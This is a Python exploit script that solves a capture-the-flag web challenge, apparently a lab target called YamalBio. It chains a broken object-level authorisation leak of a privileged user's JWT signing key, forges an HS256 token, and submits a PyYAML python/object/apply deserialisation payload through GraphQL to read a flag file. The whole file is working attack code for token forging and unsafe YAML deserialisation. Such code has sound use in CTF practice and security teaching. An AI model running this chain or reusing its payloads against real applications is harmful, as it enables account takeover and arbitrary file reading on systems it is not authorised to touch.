#!/usr/bin/env python3
"""Exploit the YamalBio / news web challenge.

Chain:
1. Register/login as a normal user.
2. Abuse BOLA on /api/users/1 to leak a privileged user's JWT signing key.
3. Forge an HS256 JWT for that privileged user.
4. Submit and commit a malicious YAML bio through GraphQL.
5. Read the command output from /api/bio.
"""

import argparse
import base64
import hashlib
import hmac
import json
import re
import secrets

import requests


DEFAULT_TARGET = "http://192.168.1.128:5000"
FLAG_RE = re.compile(r"(?:CTF|MPTC|flag)\{[^}]+\}")


def b64url_json(data: dict) -> str:
    raw = json.dumps(data, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def forge_jwt(user: dict) -> str:
    header = {"alg": "HS256", "typ": "JWT"}
    payload = {
        "user_id": user["id"],
        "name": user["name"],
        "sign_key": user["sign_key"],
    }
    signing_input = f"{b64url_json(header)}.{b64url_json(payload)}"
    signature = hmac.new(
        user["sign_key"].encode(), signing_input.encode(), hashlib.sha256
    ).digest()
    return signing_input + "." + base64.urlsafe_b64encode(signature).rstrip(b"=").decode()


def main() -> None:
    parser = argparse.ArgumentParser(description="Solve YamalBio news challenge")
    parser.add_argument("--target", default=DEFAULT_TARGET)
    args = parser.parse_args()

    target = args.target.rstrip("/")
    session = requests.Session()

    username = "u" + secrets.token_hex(4)
    password = "P@ss" + secrets.token_hex(8)
    session.post(f"{target}/api/signup", json={"name": username, "password": password}, timeout=10).raise_for_status()
    login = session.post(f"{target}/api/login", json={"name": username, "password": password}, timeout=10)
    login.raise_for_status()
    token = login.json().get("token") or login.json().get("access_token")
    print(f"[+] Registered normal user: {username}")

    normal_headers = {"Authorization": f"Bearer {token}"}
    leaked = session.get(f"{target}/api/users/1", headers=normal_headers, timeout=10)
    leaked.raise_for_status()
    privileged_user = leaked.json()
    print(f"[+] BOLA leaked privileged user: {privileged_user['name']}")

    forged_token = forge_jwt(privileged_user)
    privileged_headers = {"Authorization": f"Bearer {forged_token}"}
    print("[+] Forged privileged HS256 JWT")

    flag_path = "C:/Users/Jamal/Workspaces/dev/ctf-final/challenges/yaml/flag.txt"
    yaml_payload = (
        "flag2: !<tag:yaml.org,2002:python/object/apply:builtins.next> "
        "[!<tag:yaml.org,2002:python/object/apply:builtins.open> "
        f"[\"{flag_path}\"]]"
    )
    submit_query = """
    mutation SubmitBio($payload: String!) {
      submitBio(payload: $payload) { id status message }
    }
    """
    submit = session.post(
        f"{target}/graphql",
        headers=privileged_headers,
        json={"query": submit_query, "variables": {"payload": yaml_payload}},
        timeout=10,
    )
    submit.raise_for_status()
    submission_id = submit.json()["data"]["submitBio"]["id"]
    print(f"[+] Submitted malicious YAML bio: id={submission_id}")

    commit_query = """
    mutation CommitBio($submissionId: Int!) {
      commitBio(submissionId: $submissionId) { status message }
    }
    """
    commit = session.post(
        f"{target}/graphql",
        headers=privileged_headers,
        json={"query": commit_query, "variables": {"submissionId": submission_id}},
        timeout=10,
    )
    commit.raise_for_status()
    print("[+] Committed malicious YAML bio")

    bio = session.get(f"{target}/api/bio", timeout=10)
    bio.raise_for_status()
    match = FLAG_RE.search(bio.text)
    if not match:
        raise SystemExit("[-] Flag not found in /api/bio")
    print(f"[+] FLAG: {match.group(0)}")


if __name__ == "__main__":
    main()
